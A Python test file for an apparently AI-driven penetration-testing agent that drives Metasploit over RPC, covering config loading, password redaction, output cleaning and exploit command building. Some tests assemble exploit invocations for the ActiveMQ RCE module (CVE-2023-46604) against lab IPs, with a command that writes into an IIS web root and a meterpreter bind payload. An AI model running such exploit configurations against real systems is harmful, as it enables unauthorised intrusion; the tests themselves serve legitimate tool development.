from __future__ import annotations

from pathlib import Path

from agent.core.config import apply_runtime_environment, load_app_config
from agent.core.executor import ToolExecutor
from agent.core.executor import _build_metasploit_exploit
from agent.core.models import Decision, PolicyDecision, ToolCall
from agent.core.tool_registry import ToolRegistry
from agent.integrations.metasploit import (
    MetasploitRPCConfig,
    MetasploitRPCResult,
    clean_metasploit_output,
    normalize_console_script,
    normalize_rpc_payload,
    redact_metasploit_script,
)
from agent.storage.evidence import EvidenceStore
from agent.storage.session import SessionStore


def test_metasploit_script_helpers_normalize_and_redact() -> None:
    script = "use exploit/test; set RHOSTS 192.168.78.130; set PASSWORD secret; check; exit"

    normalized = normalize_console_script(script, workspace="netsec-agent")
    redacted = redact_metasploit_script(normalized)

    assert normalized.startswith("workspace -a netsec-agent\nworkspace netsec-agent\n")
    assert "exit" not in normalized
    assert "set PASSWORD ***" in redacted
    assert "secret" not in redacted


def test_config_driven_metasploit_runtime_environment(tmp_path: Path, monkeypatch) -> None:
    for key in (
        "NETSEC_MSF_ADAPTER",
        "NETSEC_MSF_AUTO_START",
        "MSF_RPC_HOST",
        "MSF_RPC_PORT",
        "MSF_RPC_SSL",
        "MSF_RPC_URI",
        "MSF_RPC_USER",
        "MSF_RPC_PASS",
        "MSF_RPC_TIMEOUT",
        "MSF_WORKSPACE",
    ):
        monkeypatch.delenv(key, raising=False)
    monkeypatch.setenv("NETSEC_TEST_MSF_PASS", "configured-secret")
    config_path = tmp_path / "runtime.yaml"
    config_path.write_text(
        f"""
runtime_profile:
  name: config-driven
run:
  mode: safe_recon
  output_dir: {tmp_path.as_posix()}/runs
scope:
  allowed_hosts: []
llm:
  provider: deepseek_official
  base_url: https://api.deepseek.com
  api_path: /chat/completions
  model: deepseek-v4-pro
  auth_env: DEEPSEEK_API_KEY
integrations:
  metasploit:
    enabled: true
    adapter: rpc
    auto_start_rpc: false
    host: 127.0.0.1
    port: 55553
    ssl: false
    uri: /api/
    username: netsec
    password_env: NETSEC_TEST_MSF_PASS
    password: netsec-pass
    workspace: netsec-test
    timeout_seconds: 77
""",
        encoding="utf-8",
    )

    applied = apply_runtime_environment(load_app_config(config_path))
    rpc = MetasploitRPCConfig.from_env()

    assert applied["NETSEC_MSF_ADAPTER"] == "rpc"
    assert applied["NETSEC_MSF_AUTO_START"] == "0"
    assert applied["MSF_RPC_PASS"] == "***"
    assert rpc.host == "127.0.0.1"
    assert rpc.port == 55553
    assert rpc.username == "netsec"
    assert rpc.workspace == "netsec-test"
    assert rpc.timeout_seconds == 77
    assert rpc.password == "configured-secret"


def test_config_driven_online_search_environment(tmp_path: Path, monkeypatch) -> None:
    for key in (
        "NETSEC_ONLINE_SEARCH_ENABLED",
        "NETSEC_ONLINE_SEARCH_DEFAULT_MODE",
        "NETSEC_ONLINE_SEARCH_DEFAULT_PROVIDER",
        "DUCKDUCKGO_ENABLED",
        "NETSEC_SEARXNG_URL",
        "NETSEC_TAVILY_API_KEY_ENV",
    ):
        monkeypatch.delenv(key, raising=False)
    config_path = tmp_path / "runtime.yaml"
    config_path.write_text(
        f"""
runtime_profile:
  name: search-config
run:
  mode: standard_verify
  output_dir: {tmp_path.as_posix()}/runs
scope:
  allowed_hosts: []
llm:
  provider: deepseek_official
  base_url: https://api.deepseek.com
  api_path: /chat/completions
  model: deepseek-v4-pro
  auth_env: DEEPSEEK_API_KEY
online_search:
  enabled: true
  default_mode: auto
  default_provider: searxng
  providers:
    duckduckgo_html:
      enabled: false
    searxng:
      enabled: true
      base_url: http://127.0.0.1:18888
    tavily:
      enabled: true
      api_key_env: NETSEC_TEST_TAVILY_KEY
""",
        encoding="utf-8",
    )

    applied = apply_runtime_environment(load_app_config(config_path))

    assert applied["NETSEC_ONLINE_SEARCH_ENABLED"] == "1"
    assert applied["NETSEC_ONLINE_SEARCH_DEFAULT_PROVIDER"] == "searxng"
    assert applied["DUCKDUCKGO_ENABLED"] == "0"
    assert applied["NETSEC_SEARXNG_URL"] == "http://127.0.0.1:18888"
    assert applied["NETSEC_TAVILY_API_KEY_ENV"] == "NETSEC_TEST_TAVILY_KEY"


def test_example_config_provides_local_metasploit_rpc_default_password(monkeypatch) -> None:
    for key in ("MSF_RPC_PASS", "NETSEC_MSF_ADAPTER", "NETSEC_MSF_AUTO_START"):
        monkeypatch.delenv(key, raising=False)

    applied = apply_runtime_environment(load_app_config("configs/runtime.example.yaml"))
    rpc = MetasploitRPCConfig.from_env()

    assert applied["MSF_RPC_PASS"] == "***"
    assert rpc.username == "msf"
    assert rpc.port == 55552
    assert rpc.password == "netsec-pass"


def test_metasploit_exploit_quotes_windows_cmd_option_and_uses_line_script() -> None:
    registry = ToolRegistry.from_file("configs/tools.example.yaml")
    tool = registry.get("metasploit_exploit")

    command = _build_metasploit_exploit(
        tool,
        {
            "module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604",
            "target": "192.168.78.130",
            "rport": 61616,
            "payload": "cmd/windows/generic",
            "lhost": "192.168.78.129",
            "lport": 4445,
            "extra_options": {
                "SRVHOST": "192.168.78.129",
                "SRVPORT": 8080,
                "CMD": r"cmd.exe /c whoami > C:\inetpub\wwwroot\pwn.txt",
            },
        },
    )

    script = command[command.index("-x") + 1]
    assert "\nset CMD " in script
    assert 'set CMD "cmd.exe /c whoami > C:\\\\inetpub\\\\wwwroot\\\\pwn.txt"' in script
    assert "set LHOST" not in script
    assert "set LPORT" not in script
    assert "; set CMD" not in script


def test_metasploit_exploit_hardens_bad_target_and_bind_options() -> None:
    registry = ToolRegistry.from_file("configs/tools.example.yaml")
    tool = registry.get("metasploit_exploit")

    command = _build_metasploit_exploit(
        tool,
        {
            "module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604",
            "target": "192.168.78.130",
            "rport": 61616,
            "payload": "cmd/windows/http/x64/meterpreter/bind_tcp",
            "lhost": "0.0.0.0",
            "lport": 5555,
            "extra_options": {
                "RHOST": "0.0.0.0",
                "LHOST": "0.0.0.0",
                "LPORT": "5555",
                "AutoCheck": "false",
            },
        },
    )

    script = command[command.index("-x") + 1]
    assert "set RHOSTS 192.168.78.130" in script
    assert "set RHOST 0.0.0.0" not in script
    assert "set LHOST" not in script
    assert "set LPORT 5555" in script


def test_normalize_rpc_payload_decodes_bytes_keys_and_values() -> None:
    payload = normalize_rpc_payload({b"result": b"success", b"token": b"TEMPsecret", b"nested": [{b"id": b"1"}]})

    assert payload == {"result": "success", "token": "TEMPsecret", "nested": [{"id": "1"}]}


def test_clean_metasploit_output_removes_banner_but_keeps_module_evidence() -> None:
    raw = """
       =[ metasploit v6.4.116-dev                               ]
+ -- --=[ 2,623 exploits - 1,326 auxiliary - 1,710 payloads     ]
Metasploit Documentation: https://docs.metasploit.com/
[-] Database not connected
IIIIII    dTb.dTb        _.---._
I love shells --egypt

       Name: Apache ActiveMQ Unauthenticated Remote Code Execution
     Module: exploit/multi/misc/apache_activemq_rce_cve_2023_46604
 Check supported:
       Yes
References:
  CVE: CVE-2023-46604
"""

    cleaned = clean_metasploit_output(raw)

    assert "Database not connected" not in cleaned
    assert "Metasploit Documentation" not in cleaned
    assert "I love shells" not in cleaned
    assert "Module: exploit/multi/misc/apache_activemq_rce_cve_2023_46604" in cleaned
    assert "CVE-2023-46604" in cleaned


def test_clean_metasploit_output_preserves_rpc_json() -> None:
    raw = '{"type":"metasploit_module_info","module":"exploit/multi/misc/example","info":{"name":"Example"}}'

    assert clean_metasploit_output(raw) == raw


def test_executor_rpc_failure_persists_metasploit_state(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("NETSEC_MSF_ADAPTER", "rpc")
    monkeypatch.setenv("MSF_WORKSPACE", "netsec-agent")
    monkeypatch.delenv("MSF_RPC_PASS", raising=False)

    registry = ToolRegistry.from_file("configs/tools.example.yaml")
    tool = registry.get("metasploit_check")
    store = EvidenceStore(tmp_path / "run")
    session = SessionStore(store.run_dir, store.run_id)
    executor = ToolExecutor(store, dry_run=False, session_store=session)
    call = ToolCall(
        tool_id=tool.id,
        arguments={
            "module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604",
            "target": "192.168.78.130",
            "rport": "61616",
        },
    )
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    output = executor.execute(tool, decision)
    state = session.load_metasploit_state()

    assert output.status == "failed"
    assert output.command[0] == "metasploit-rpc"
    assert state is not None
    assert state["kind"] == "rpc_error"
    assert state["tool_id"] == "metasploit_check"
    assert state["workspace"] == "netsec-agent"


def test_executor_rpc_success_persists_check_result_and_sessions(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("NETSEC_MSF_ADAPTER", "rpc")
    monkeypatch.setenv("MSF_RPC_PASS", "netsec-pass")

    class FakeRPCClient:
        def __init__(self, _config) -> None:
            pass

        def run_console_script(self, script: str, *, timeout_seconds: int | None = None) -> MetasploitRPCResult:
            return MetasploitRPCResult(
                status="success",
                stdout="[*] 192.168.78.130:61616 - The target appears to be vulnerable. CVE-2023-46604\n",
                stderr="",
                returncode=0,
                command_script=script,
                rpc_state={
                    "adapter": "rpc",
                    "workspace": "netsec-agent",
                    "sessions": {"1": {"type": "shell"}},
                    "module_stats": {"exploits": 1},
                },
            )

    monkeypatch.setattr("agent.core.executor.MetasploitRPCClient", FakeRPCClient)
    registry = ToolRegistry.from_file("configs/tools.example.yaml")
    tool = registry.get("metasploit_check")
    store = EvidenceStore(tmp_path / "run")
    session = SessionStore(store.run_dir, store.run_id)
    executor = ToolExecutor(store, dry_run=False, session_store=session)
    decision = PolicyDecision(
        Decision.ALLOW,
        ("test",),
        ToolCall(
            tool_id=tool.id,
            arguments={
                "module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604",
                "target": "192.168.78.130",
                "rport": "61616",
            },
        ),
    )

    output = executor.execute(tool, decision)
    state = session.load_metasploit_state()

    assert output.status == "success"
    assert state is not None
    assert state["kind"] == "rpc_result"
    assert state["module"] == "exploit/multi/misc/apache_activemq_rce_cve_2023_46604"
    assert state["target"] == "192.168.78.130"
    assert state["check_result"]["status"] == "vulnerable"
    assert state["state"]["sessions"]["1"]["type"] == "shell"


def test_workspace_state_rpc_uses_structured_api_without_console(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("NETSEC_MSF_ADAPTER", "rpc")
    monkeypatch.setenv("MSF_RPC_HOST", "127.0.0.1")
    monkeypatch.setenv("MSF_RPC_PORT", "55552")
    monkeypatch.setenv("MSF_RPC_PASS", "netsec-pass")

    class FakeRPCClient:
        def __init__(self, _config) -> None:
            pass

        def read_workspace_state(self) -> MetasploitRPCResult:
            return MetasploitRPCResult(
                status="success",
                stdout='{"type":"metasploit_workspace_state","workspace":"netsec-agent","counts":{"hosts":1,"services":2,"vulns":0,"sessions":1,"jobs":0},"sessions":{"1":{"type":"shell"}},"jobs":{}}',
                stderr="",
                returncode=0,
                command_script="rpc.workspace_state",
                rpc_state={"adapter": "rpc", "workspace": "netsec-agent", "sessions": {"1": {"type": "shell"}}},
            )

    monkeypatch.setattr("agent.core.executor.MetasploitRPCClient", FakeRPCClient)
    registry = ToolRegistry.from_file("configs/tools.example.yaml")
    tool = registry.get("metasploit_workspace_state")
    store = EvidenceStore(tmp_path / "run")
    session = SessionStore(store.run_dir, store.run_id)
    executor = ToolExecutor(store, dry_run=False, session_store=session)

    output = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"adapter": "rpc"})),
    )

    assert output.status == "success"
    assert output.command == ("metasploit-rpc", "http://127.0.0.1:55552/api/", "workspace_state")
    assert output.parsed_findings[0]["counts"]["sessions"] == 1


def test_module_search_rpc_uses_native_module_search_without_console(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("NETSEC_MSF_ADAPTER", "rpc")
    monkeypatch.setenv("MSF_RPC_HOST", "127.0.0.1")
    monkeypatch.setenv("MSF_RPC_PORT", "55552")
    monkeypatch.setenv("MSF_RPC_PASS", "netsec-pass")

    class FakeRPCClient:
        def __init__(self, _config) -> None:
            self.console_called = False

        def run_console_script(self, script: str, *, timeout_seconds: int | None = None) -> MetasploitRPCResult:
            raise AssertionError("metasploit_module_search should not use console RPC")

        def search_modules(self, query: str, *, max_results: int = 20) -> MetasploitRPCResult:
            return MetasploitRPCResult(
                status="success",
                stdout=(
                    '{"type":"metasploit_module_search","query":"iis","count":1,'
                    '"modules":[{"name":"exploit/windows/iis/example","rank":"excellent",'
                    '"description":"Example IIS CVE-2024-0001 module","check":true}],"errors":{}}'
                ),
                stderr="",
                returncode=0,
                command_script=f"rpc.module.search {query}",
                rpc_state={"adapter": "rpc", "module_search": {"query": query}},
            )

    monkeypatch.setattr("agent.core.executor.MetasploitRPCClient", FakeRPCClient)
    registry = ToolRegistry.from_file("configs/tools.example.yaml")
    tool = registry.get("metasploit_module_search")
    store = EvidenceStore(tmp_path / "run")
    session = SessionStore(store.run_dir, store.run_id)
    executor = ToolExecutor(store, dry_run=False, session_store=session)

    output = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"query": "iis", "adapter": "rpc"})),
    )

    assert output.status == "success"
    assert output.command[:3] == ("metasploit-rpc", "http://127.0.0.1:55552/api/", "module.search")
    assert output.parsed_findings[0]["module"] == "exploit/windows/iis/example"
    assert "/dev/tty" not in output.stdout


def test_module_options_rpc_uses_native_info_without_console(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("NETSEC_MSF_ADAPTER", "rpc")
    monkeypatch.setenv("MSF_RPC_HOST", "127.0.0.1")
    monkeypatch.setenv("MSF_RPC_PORT", "55552")
    monkeypatch.setenv("MSF_RPC_PASS", "netsec-pass")

    class FakeRPCClient:
        def __init__(self, _config) -> None:
            pass

        def run_console_script(self, script: str, *, timeout_seconds: int | None = None) -> MetasploitRPCResult:
            raise AssertionError("metasploit_module_options should not use console RPC")

        def module_info(self, module: str) -> MetasploitRPCResult:
            return MetasploitRPCResult(
                status="success",
                stdout=(
                    '{"type":"metasploit_module_info","module":"exploit/windows/winrm/example",'
                    '"info":{"name":"Example WinRM","rank":"excellent","check":true,'
                    '"description":"Example CVE-2025-0001 module"},'
                    '"options":{"RHOSTS":{"required":true},"RPORT":{"required":false}},'
                    '"target_compatible_payloads":[],"errors":{}}'
                ),
                stderr="",
                returncode=0,
                command_script=f"rpc.module.info {module}",
                rpc_state={"adapter": "rpc", "module_info": {"module": module}},
            )

    monkeypatch.setattr("agent.core.executor.MetasploitRPCClient", FakeRPCClient)
    registry = ToolRegistry.from_file("configs/tools.example.yaml")
    tool = registry.get("metasploit_module_options")
    store = EvidenceStore(tmp_path / "run")
    session = SessionStore(store.run_dir, store.run_id)
    executor = ToolExecutor(store, dry_run=False, session_store=session)

    output = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"module": "exploit/windows/winrm/example", "adapter": "rpc"})),
    )

    assert output.status == "success"
    assert output.command[:3] == ("metasploit-rpc", "http://127.0.0.1:55552/api/", "module.info")
    assert output.parsed_findings[0]["check_supported"] is True
    assert output.parsed_findings[0]["required_options"] == ["RHOSTS"]
    assert "/dev/tty" not in output.stdout
